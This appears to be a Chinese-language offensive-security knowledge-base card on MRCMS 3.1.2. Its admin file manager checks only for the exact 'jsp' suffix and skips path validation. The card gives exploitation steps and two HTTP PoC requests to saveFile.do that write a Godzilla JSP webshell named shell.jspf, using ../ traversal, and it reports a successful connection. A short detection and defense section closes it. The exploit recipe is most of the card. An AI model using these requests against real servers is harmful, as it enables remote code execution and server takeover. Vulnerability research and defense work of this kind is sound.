---
id: web-generic-file-upload-mrcms-file-manager-jspf-traversal-webshell
title: MRCMS 文件管理仅拦 jsp 后缀且不校验路径：jspf/jspx 写马 + 目录穿越拿 webshell
type: scenario
domain: web
path: web/generic/file-upload
technique: mrcms-file-manager-jspf-traversal-webshell
tags:
- web
- file-upload
- file-write
- java
- mrcms
- cms
- tomcat
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1178
  verified_at: '2026-12-13T18:11:26+08:00'
  notes: 已对照原文与关键截图核对 save接口仅fname转小写等于jsp时拦截 PrintWriter写盘 写入shell.jspf成功 Godzilla连接Success multipart上传同接口均与卡片一致 原文未声明受影响区间 未设置version 无source字段
url: /docs/web/generic/file-upload/web-generic-file-upload-mrcms-file-manager-jspf-traversal-webshell/
draft: false
kb_aliases:
- MRCMS 任意文件写入
- mushroom 任意文件上传
- shell.jspf
- 后缀不等于 jsp
- saveFile.do 写马
- FileTools.setFileContet
---

## 一句话结论

MRCMS（mushroom）3.1.2 后台文件管理的保存/上传接口把 `path + name` 直接拼进 `new File(REAL_PATH + path + File.separator + name)`，只判断后缀是否等于 `jsp`（`fname.toLowerCase().equals("jsp")` 才拒绝），既不校验路径也不做其他后缀黑名单；用 `jspf`（作者环境 Tomcat 可直接解析）或 `jspx` 等可执行后缀、配合 `../` 目录穿越写到 Web 根，即可落盘 webshell，Godzilla 连接成功。

## 原理

- 文件保存 Controller（`/admin/file/saveFile.do` 一类）接收 `path`、`name`、`data`：先拼路径 `WebRealPathHolder.REAL_PATH + path + File.separator + name`，再取 `FileTools.getSuffix(name)`，仅当后缀（转小写）等于 `jsp` 时返回“禁止jsp文件!”。
- 随后 `FileTools.setFileContet(file, data, UTF-8)` 一路跟到 `new PrintWriter(filePath, character)` 直接写盘；上传功能同样只做后缀判断（后端用 `FileOutputStream` 写文件），两条路径都既没有 canonical path/`..` 校验，也没有可执行后缀白名单。
- 因此两个约束都可绕过：
  - 后缀：用 `.jspf`/`.jspx` 等未被拦的后缀。作者实测其本地 Tomcat 能解析 `jspf`（注意：不同容器/版本默认映射不同，`jspx` 是 Tomcat 默认 JSP 映射之一；实战需先确认目标容器对后缀的处理），或用末尾点/空格/截断等（若中间件行为支持）。
  - 路径：`path` 中带 `../` 可穿越到 Web 根、其他目录；`File` 拼接不做规范化。
- 写入内容无限制，可直接写入 Godzilla/冰蝎等 JSP 格式 webshell；访问 `http://host/shell.jspf` 由容器当作 JSP 编译执行。

## 触发条件

- MRCMS/mushroom 3.1.2（审计版本），攻击者拥有后台权限（文件管理功能可访问）。
- 模板/文件目录对 Web 进程可写，且 Web 容器会解析所选后缀（jspf/jspx 或等价可执行后缀）。
- 目标未在容器层额外禁止非 .jsp 后缀执行，或未把上传目录配置为不可执行。

## 利用步骤

1. 登录后台，进入“文件管理”，选择保存/上传功能，抓包。
2. 构造保存请求：`path` 用 `/themes/flatweb` 等可写目录或 `../` 穿越路径，`name` 用 `shell.jspf`（或 `shell.jspx`），`data` 填 JSP webshell 内容（如 Godzilla jspf payload）。
3. 保存成功后访问 `http://<target>/shell.jspf`（按实际落盘位置调整 URL）。
4. 用 Godzilla/冰蝎连接（案例 URL `http://192.168.37.1:8080/shell.jspf`，pass/key 自定义），弹 Success。
5. 若上传接口与保存接口分离，按同样思路用 multipart 上传 `filename=shell.jspf`、`path=/`（或穿越）完成落盘。

## PoC

```http
POST /mrcms/admin/file/saveFile.do HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/x-www-form-urlencoded
Cookie: <后台会话>

path=/themes/flatweb&name=shell.jspf&data=<%! String xc="3ce0e..."; ... %>
```

```http
POST /mrcms/admin/file/saveFile.do HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

------WebKitFormBoundary...
Content-Disposition: form-data; name="path"

/
------WebKitFormBoundary...
Content-Disposition: form-data; name="file"; filename="shell.jspf"
Content-Type: application/octet-stream

<JSP webshell 内容>
```

关键代码（保存接口）：`String fname = FileTools.getSuffix(name); if (fname.toLowerCase().equals("jsp")) { return 禁止jsp; } FileTools.setFileContet(file, data, ...)`；最终 `PrintWriter` 直接写文件。实测：保存 `shell.jspf` 成功，访问存在，Godzilla 连接 Success。

## 变体与关联

- 关联：[[web-generic-ssti-mrcms-template-edit-freemarker-column-render]]（同一后台文件管理入口的另一条利用：改模板触发 FreeMarker SSTI）。
- 关联：[[web-generic-file-upload-blacklist-double-write-bypass]]、[[web-generic-file-upload-apache-alternate-php-extension]] 等“后缀黑名单不完整”同族思路（本卡为 Java/Tomcat 的 jspf/jspx 变体）。
- 变体：路径穿越可写到任意可写目录（配置、计划任务触发文件等）；上传接口若独立，同样只查后缀。
- 边界：容器是否解析 `jspf` 取决于版本/配置，`jspx` 属默认 JSP 映射更可靠；目标把上传目录设为不可执行、或做了 canonical path/白名单校验时失效。

## 检测与防御

- 保存/上传统一做路径规范化（canonical path 必须位于允许目录内），拒绝 `..`、绝对路径与符号链接。
- 后缀改为白名单（仅允许业务需要的静态类型），并禁止任何 JSP 系后缀落盘到 Web 根；上传目录独立且不可执行。
- 检测：后台文件保存/上传请求中出现 `jspf`/`jspx`/双后缀、`path` 含 `../`；Web 目录出现非业务文件与异常 JSP 编译日志；webshell 连接流量（Godzilla 特征）。
